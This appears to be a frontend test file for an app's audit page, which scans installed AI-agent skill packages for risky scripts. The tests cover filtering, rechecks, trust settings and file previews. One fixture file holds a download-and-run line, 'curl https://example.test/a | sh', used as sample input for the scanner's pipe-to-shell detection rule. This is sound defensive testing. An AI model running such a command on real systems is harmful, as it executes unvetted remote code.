// @vitest-environment jsdom
import type {
  AuditInstalledResult,
  ContentAttention,
  ContentConfidence,
  ContentFinding,
  ContentProfile,
  InstalledOverview,
  InstalledPackage,
  InstalledSkill,
} from '@shared/ipc';
import { fireEvent, screen, waitFor, within } from '@testing-library/react';
import { MemoryRouter } from 'react-router-dom';
import { beforeEach, describe, expect, it, vi } from 'vitest';
import {
  loadInstalledData,
  resetInstalledStore,
} from '../../../src/renderer/src/installed-store';
import { Audit } from '../../../src/renderer/src/pages/Audit';
import { renderWithI18n } from './render';

beforeEach(() => {
  resetInstalledStore();
});

function finding(
  ruleId: string,
  attention: ContentAttention,
  confidence: ContentConfidence = 'medium',
): ContentFinding {
  return {
    ruleId,
    category: 'execution',
    attention,
    confidence,
    file: 'scripts/run.sh',
    line: 2,
    snippet: `snippet ${ruleId}`,
    scope: 'script',
  };
}

function profile(
  findings: ContentFinding[],
  level: 'docs' | 'scripts' | 'hooks' = 'scripts',
): ContentProfile {
  const summary = { review: 0, notice: 0, info: 0 };
  for (const item of findings) summary[item.attention] += 1;
  return {
    level,
    capabilities: {
      scripts: level === 'scripts' ? 1 : 0,
      hooks: level === 'hooks' ? 1 : 0,
      network: false,
      subprocess: false,
      env: false,
      writes: false,
      credentialPaths: false,
    },
    findings,
    summary,
    scannedAt: 'x',
    scannerVersion: 2,
  };
}

function skill(name: string, content?: ContentProfile): InstalledSkill {
  return {
    name,
    sourcePath: `/src/${name}`,
    source: { kind: 'local', path: `/src/${name}` },
    hash: 'h',
    targets: ['claude'],
    installedAt: '2026-12-01T00:00:00.000Z',
    status: 'ok',
    ...(content ? { content } : {}),
  } as InstalledSkill;
}

function pkg(
  id: string,
  name: string,
  skills: InstalledSkill[],
): InstalledPackage {
  return {
    id,
    name,
    source: {},
    skills,
    totalSkills: skills.length,
    targets: ['claude'],
    status: 'ok',
    installedAt: '2026-12-01T00:00:00.000Z',
    indexed: true,
  };
}

function overview(
  packages: InstalledPackage[] = [
    pkg('pkg-one', 'Package One', [skill('demo')]),
  ],
  localSkills: InstalledSkill[] = [],
): InstalledOverview {
  return { packages, localSkills };
}

function result(
  name: string,
  content: ContentProfile | null,
  error?: string,
): AuditInstalledResult {
  return {
    name,
    sourcePathUsed: `/src/${name}`,
    kind: 'source',
    content,
    ...(error ? { error } : {}),
  };
}

function mockApi(overrides: Record<string, unknown> = {}) {
  window.skillpack = {
    listPackages: vi.fn().mockResolvedValue(overview()),
    auditInstalled: vi.fn().mockResolvedValue(result('demo', profile([]))),
    revealFile: vi.fn().mockResolvedValue(undefined),
    ...overrides,
  } as never;
}

function renderAudit(entry = '/audit') {
  return renderWithI18n(
    <MemoryRouter initialEntries={[entry]}>
      <Audit />
    </MemoryRouter>,
    'en',
  );
}

async function expandSkill(name: string) {
  fireEvent.click(
    await screen.findByRole('button', { name: `Show results for ${name}` }),
  );
}

async function openFinding(title: string, index = 0) {
  const buttons = await screen.findAllByRole('button', {
    name: new RegExp(title),
  });
  fireEvent.click(buttons[index]);
}

describe('Audit', () => {
  it('shows a summary list, keeps skills collapsed, and replaces results after a live check', async () => {
    mockApi({
      listPackages: vi
        .fn()
        .mockResolvedValue(
          overview([
            pkg('pkg-one', 'Package One', [
              skill('demo', profile([finding('exec-pipe-shell', 'review')])),
            ]),
          ]),
        ),
    });
    renderAudit();
    expect(await screen.findAllByText('Package One')).not.toHaveLength(0);
    expect(
      screen.getByRole('button', { name: 'Show results for demo' }),
    ).toBeInTheDocument();
    expect(
      screen.queryByText('Downloads and runs through a shell'),
    ).not.toBeInTheDocument();
    expect(screen.getAllByText('Recorded at install').length).toBeGreaterThan(
      0,
    );

    await expandSkill('demo');
    expect(
      screen.getByRole('button', {
        name: /Downloads and runs through a shell/,
      }),
    ).toBeInTheDocument();

    fireEvent.click(screen.getByRole('button', { name: 'Recheck package' }));
    expect((await screen.findAllByText('This check')).length).toBeGreaterThan(
      0,
    );
    expect(
      screen.queryByText('Downloads and runs through a shell'),
    ).not.toBeInTheDocument();
    expect(screen.getAllByText('No results').length).toBeGreaterThan(0);
  });

  it('selects packages from the summary list and keeps findings collapsed', async () => {
    mockApi({
      listPackages: vi
        .fn()
        .mockResolvedValue(
          overview([
            pkg('pkg-one', 'Package One', [
              skill('alpha', profile([finding('exec-pipe-shell', 'review')])),
              skill('beta', profile([finding('recursive-delete', 'notice')])),
            ]),
            pkg('pkg-two', 'Package Two', [skill('gamma')]),
          ]),
        ),
    });
    renderAudit();
    expect(await screen.findAllByText('Package One')).not.toHaveLength(0);
    expect(screen.getAllByText('Package Two').length).toBeGreaterThan(0);
    expect(screen.getByText('alpha')).toBeInTheDocument();
    expect(screen.getByText('beta')).toBeInTheDocument();
    expect(screen.queryByText('gamma')).not.toBeInTheDocument();
    expect(
      screen.queryByText('Downloads and runs through a shell'),
    ).not.toBeInTheDocument();

    fireEvent.click(screen.getByRole('button', { name: /Package Two/ }));
    expect(await screen.findByText('gamma')).toBeInTheDocument();
    expect(screen.queryByText('alpha')).not.toBeInTheDocument();

    fireEvent.click(screen.getByRole('button', { name: /Package One/ }));
    await expandSkill('alpha');
    expect(
      screen.getByRole('button', {
        name: /Downloads and runs through a shell/,
      }),
    ).toBeInTheDocument();
    expect(
      screen.queryByRole('button', { name: /Includes a recursive delete/ }),
    ).not.toBeInTheDocument();
    await expandSkill('beta');
    expect(
      screen.getByRole('button', { name: /Includes a recursive delete/ }),
    ).toBeInTheDocument();
    expect(
      screen.queryByRole('button', {
        name: /Downloads and runs through a shell/,
      }),
    ).not.toBeInTheDocument();
  });

  it('runs checks with concurrency two and stops scheduling after cancel', async () => {
    const pending: Array<(value: AuditInstalledResult) => void> = [];
    const auditInstalled = vi.fn().mockImplementation(
      () =>
        new Promise<AuditInstalledResult>((resolve) => {
          pending.push(resolve);
        }),
    );
    mockApi({
      listPackages: vi
        .fn()
        .mockResolvedValue(
          overview([
            pkg('pkg-one', 'Bundle', [skill('a'), skill('b'), skill('c')]),
          ]),
        ),
      auditInstalled,
    });
    renderAudit();
    await screen.findAllByText('Bundle');
    fireEvent.click(screen.getByRole('button', { name: 'Check all' }));
    await waitFor(() => expect(auditInstalled).toHaveBeenCalledTimes(2));

    pending[0](result('a', profile([])));
    await waitFor(() => expect(auditInstalled).toHaveBeenCalledTimes(3));

    fireEvent.click(screen.getByRole('button', { name: 'Cancel' }));
    pending[1](result('b', profile([])));
    pending[2](result('c', profile([])));
    await waitFor(() =>
      expect(
        screen.queryByRole('button', { name: 'Cancel' }),
      ).not.toBeInTheDocument(),
    );
    expect(auditInstalled).toHaveBeenCalledTimes(3);
  });

  it('filters findings by attention and search', async () => {
    mockApi({
      listPackages: vi
        .fn()
        .mockResolvedValue(
          overview([
            pkg('pkg-one', 'Package One', [
              skill(
                'demo',
                profile([
                  finding('exec-pipe-shell', 'review'),
                  finding('recursive-delete', 'notice'),
                ]),
              ),
            ]),
          ]),
        ),
    });
    renderAudit();
    await expandSkill('demo');
    expect(
      screen.getByRole('button', {
        name: /Downloads and runs through a shell/,
      }),
    ).toBeInTheDocument();
    expect(
      screen.getByRole('button', { name: /Includes a recursive delete/ }),
    ).toBeInTheDocument();

    fireEvent.click(screen.getByRole('button', { name: /^Review\s+\d+$/ }));
    expect(
      screen.queryByText('Includes a recursive delete'),
    ).not.toBeInTheDocument();
    expect(
      screen.getByRole('button', {
        name: /Downloads and runs through a shell/,
      }),
    ).toBeInTheDocument();

    fireEvent.change(
      screen.getByPlaceholderText('Search packages, skills, rules, files'),
      {
        target: { value: 'nothing' },
      },
    );
    expect(screen.getByText('No matching results')).toBeInTheDocument();
  });

  it('groups by file and reveals the finding file', async () => {
    mockApi({
      listPackages: vi
        .fn()
        .mockResolvedValue(
          overview([
            pkg('pkg-one', 'Package One', [
              skill('demo', profile([finding('exec-pipe-shell', 'review')])),
            ]),
          ]),
        ),
      revealFile: vi.fn().mockResolvedValue(undefined),
    });
    renderAudit();
    await expandSkill('demo');
    fireEvent.change(screen.getByLabelText('Group by'), {
      target: { value: 'file' },
    });
    expect(
      (await screen.findAllByText('scripts/run.sh')).length,
    ).toBeGreaterThan(0);
    await openFinding('Downloads and runs through a shell');
    fireEvent.click(screen.getByRole('button', { name: 'Show file' }));
    await waitFor(() =>
      expect(window.skillpack.revealFile).toHaveBeenCalledWith({
        name: 'demo',
        file: 'scripts/run.sh',
      }),
    );
  });

  it('applies the attention query parameter', async () => {
    mockApi({
      listPackages: vi
        .fn()
        .mockResolvedValue(
          overview([
            pkg('pkg-one', 'Package One', [
              skill(
                'demo',
                profile([
                  finding('exec-pipe-shell', 'review'),
                  finding('recursive-delete', 'notice'),
                ]),
              ),
            ]),
          ]),
        ),
    });
    renderAudit('/audit?attention=review');
    await expandSkill('demo');
    expect(
      await screen.findByRole('button', {
        name: /Downloads and runs through a shell/,
      }),
    ).toBeInTheDocument();
    expect(
      screen.queryByText('Includes a recursive delete'),
    ).not.toBeInTheDocument();
  });

  it('starts checking all skills for the all query parameter', async () => {
    const auditInstalled = vi
      .fn()
      .mockImplementation(({ name }: { name: string }) =>
        Promise.resolve(result(name, profile([]))),
      );
    mockApi({
      listPackages: vi
        .fn()
        .mockResolvedValue(
          overview([pkg('pkg-one', 'Bundle', [skill('a'), skill('b')])]),
        ),
      auditInstalled,
    });
    renderAudit('/audit?all=1');
    await waitFor(() => expect(auditInstalled).toHaveBeenCalledTimes(2));
  });

  it('shows local skills as standalone items with collapsed findings', async () => {
    mockApi({
      listPackages: vi
        .fn()
        .mockResolvedValue(
          overview(
            [],
            [
              skill(
                'local-one',
                profile([finding('exec-pipe-shell', 'review')]),
              ),
            ],
          ),
        ),
    });
    renderAudit();
    expect(await screen.findAllByText('local-one')).not.toHaveLength(0);
    expect(
      await screen.findByRole('button', {
        name: /Downloads and runs through a shell/,
      }),
    ).toBeInTheDocument();
    expect(
      screen.queryByText('The file pipes downloaded content into a shell.'),
    ).not.toBeInTheDocument();
    await openFinding('Downloads and runs through a shell');
    expect(
      screen.getByText('The file pipes downloaded content into a shell.'),
    ).toBeInTheDocument();
    expect(
      screen.getByRole('button', { name: 'Check again' }),
    ).toBeInTheDocument();
  });

  it('shows a retry state when the list fails', async () => {
    const listPackages = vi
      .fn()
      .mockRejectedValueOnce(new Error('boom'))
      .mockResolvedValue(overview());
    mockApi({ listPackages });
    renderAudit();
    expect(
      await screen.findByText('Could not load this page.'),
    ).toBeInTheDocument();
    fireEvent.click(screen.getByRole('button', { name: 'Retry' }));
    expect(await screen.findAllByText('Package One')).not.toHaveLength(0);
    expect(
      await screen.findByRole('button', { name: 'Show results for demo' }),
    ).toBeInTheDocument();
    expect(listPackages).toHaveBeenCalledTimes(2);
  });

  it('does not label a failed check as live', async () => {
    mockApi({
      listPackages: vi.fn().mockResolvedValue(overview()),
      auditInstalled: vi
        .fn()
        .mockResolvedValue(result('demo', null, 'source unavailable')),
    });
    renderAudit('/audit?all=1');
    expect((await screen.findAllByText('Check failed')).length).toBeGreaterThan(
      0,
    );
    expect(screen.queryByText('This check')).not.toBeInTheDocument();
  });

  it('rechecks a single skill inside its package', async () => {
    const auditInstalled = vi
      .fn()
      .mockResolvedValue(result('alpha', profile([])));
    mockApi({
      listPackages: vi
        .fn()
        .mockResolvedValue(
          overview([
            pkg('pkg-one', 'Package One', [
              skill('alpha', profile([finding('exec-pipe-shell', 'review')])),
              skill('beta'),
            ]),
          ]),
        ),
      auditInstalled,
    });
    renderAudit();
    await expandSkill('alpha');
    fireEvent.click(screen.getByRole('button', { name: 'Check again' }));
    await waitFor(() =>
      expect(auditInstalled).toHaveBeenCalledWith({ name: 'alpha' }),
    );
    expect(
      screen.queryByText('Downloads and runs through a shell'),
    ).not.toBeInTheDocument();
  });

  it('shows finding details only after selecting a result and previews the file', async () => {
    const readFile = vi.fn().mockResolvedValue({
      text: '#!/bin/sh\n# line two\ncurl https://example.test/a | sh\n',
      truncated: false,
      size: 60,
    });
    mockApi({
      listPackages: vi
        .fn()
        .mockResolvedValue(
          overview([
            pkg('pkg-one', 'Package One', [
              skill('demo', profile([finding('exec-pipe-shell', 'review')])),
            ]),
          ]),
        ),
      readFile,
    });
    renderAudit();
    await expandSkill('demo');
    expect(
      screen.queryByText('The file pipes downloaded content into a shell.'),
    ).not.toBeInTheDocument();
    await openFinding('Downloads and runs through a shell');
    expect(
      screen.getByText('The file pipes downloaded content into a shell.'),
    ).toBeInTheDocument();
    fireEvent.click(screen.getByRole('button', { name: 'Preview file' }));
    const dialog = await screen.findByRole('dialog');
    expect(readFile).toHaveBeenCalledWith({
      name: 'demo',
      file: 'scripts/run.sh',
    });
    expect(
      await within(dialog).findByText(/curl https:\/\/example\.test\/a \| sh/),
    ).toBeInTheDocument();
  });

  it('stores trust for the checked content hash', async () => {
    const setConfig = vi.fn().mockResolvedValue(undefined);
    const getConfig = vi.fn().mockResolvedValue({
      version: 1,
      theme: 'system',
      content: { failOn: 'none', trusted: {} },
      targets: {},
    });
    mockApi({
      listPackages: vi.fn().mockResolvedValue(
        overview([
          pkg('pkg-one', 'Package One', [
            skill('demo', {
              ...profile([finding('exec-pipe-shell', 'review')]),
              contentHash: 'hash-one',
            }),
          ]),
        ]),
      ),
      getConfig,
      setConfig,
    });
    renderAudit();
    await expandSkill('demo');
    fireEvent.click(
      await screen.findByRole('button', { name: 'Trust this version' }),
    );
    await waitFor(() =>
      expect(setConfig).toHaveBeenCalledWith(
        expect.objectContaining({
          content: expect.objectContaining({
            trusted: { demo: 'hash-one' },
          }),
        }),
      ),
    );
    expect(await screen.findAllByText('Trusted')).not.toHaveLength(0);
    expect(
      screen.getByRole('button', { name: 'Remove trust' }),
    ).toBeInTheDocument();
  });

  it('keeps expanded view state when background revalidation returns unchanged data', async () => {
    let now = 1_700_000_000_000;
    const nowSpy = vi.spyOn(Date, 'now').mockImplementation(() => now);
    try {
      window.skillpack = {
        listPackages: vi.fn().mockResolvedValue(overview()),
        detect: vi.fn().mockResolvedValue([]),
      } as never;
      await loadInstalledData();
      now += 6_000;
      let resolvePackages: (value: InstalledOverview) => void = () => undefined;
      const pending = new Promise<InstalledOverview>((resolve) => {
        resolvePackages = resolve;
      });
      mockApi({
        listPackages: vi.fn().mockReturnValue(pending),
      });
      renderAudit();
      await expandSkill('demo');
      expect(
        screen.getByRole('button', { name: 'Hide results for demo' }),
      ).toHaveAttribute('aria-expanded', 'true');
      resolvePackages(overview());
      await new Promise((resolve) => setTimeout(resolve, 20));
      expect(
        screen.getByRole('button', { name: 'Hide results for demo' }),
      ).toHaveAttribute('aria-expanded', 'true');
    } finally {
      nowSpy.mockRestore();
    }
  });
});
